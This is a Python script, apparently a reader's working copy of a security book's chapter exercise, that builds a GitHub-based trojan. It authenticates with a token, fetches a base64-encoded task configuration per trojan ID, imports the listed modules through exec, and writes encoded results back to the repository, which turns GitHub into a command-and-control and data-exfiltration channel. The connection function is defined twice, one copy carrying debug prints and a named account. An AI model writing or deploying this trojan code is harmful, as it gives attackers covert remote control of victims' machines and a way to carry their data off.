import json, base64, sys, time, random, threading, os
from github3 import login

trojan_id = "abc"
trojan_config = f"config/{trojan_id}.json"
data_path = f"data/{trojan_id}/"

def connect_to_github():
    # В книге используются username/password, на практике рекомендуется использовать token
    gh = login(token=open("mytoken.txt").read().strip())
    repo = gh.repository("ваш_username", "chapter7")
    branch = repo.branch("master")
    return gh, repo, branch

def get_file_contents(filepath):
    print(f"[DEBUG] Getting file: {filepath}")
    gh, repo, branch = connect_to_github()
    tree = branch.commit.commit.tree.to_tree().recurse()
    for filename in tree.tree:
        if filepath in filename.path:
            print(f"[DEBUG] Found: {filename.path}")
            blob = repo.blob(filename._json_data['sha'])
            return blob.content
    print(f"[DEBUG] NOT FOUND: {filepath}")
    return None

def get_trojan_config():
    config_json = get_file_contents(trojan_config)
    config = json.loads(base64.b64decode(config_json))
    for task in config:
        if task['module'] not in sys.modules:
            exec(f"import {task['module']}")
    return config

def store_module_result(data):
    gh, repo, branch = connect_to_github()
    remote_path = f"{data_path}{random.randint(1000, 100000)}.data"
    repo.create_file(remote_path, "Commit message", base64.b64encode(data.encode()))


def connect_to_github():
    print("[DEBUG] Connecting to GitHub...")
    token = open("mytoken.txt").read().strip()
    print(f"[DEBUG] Token length: {len(token)}")
    gh = login(token=token)
    print("[DEBUG] Login OK")
    repo = gh.repository("0xNejiHyuga", "chapter-7")
    print(f"[DEBUG] Repo: {repo}")
    branch = repo.branch("main")  # или "master", проверьте какая ветка
    print(f"[DEBUG] Branch: {branch}")
    return gh, repo, branch
connect_to_github()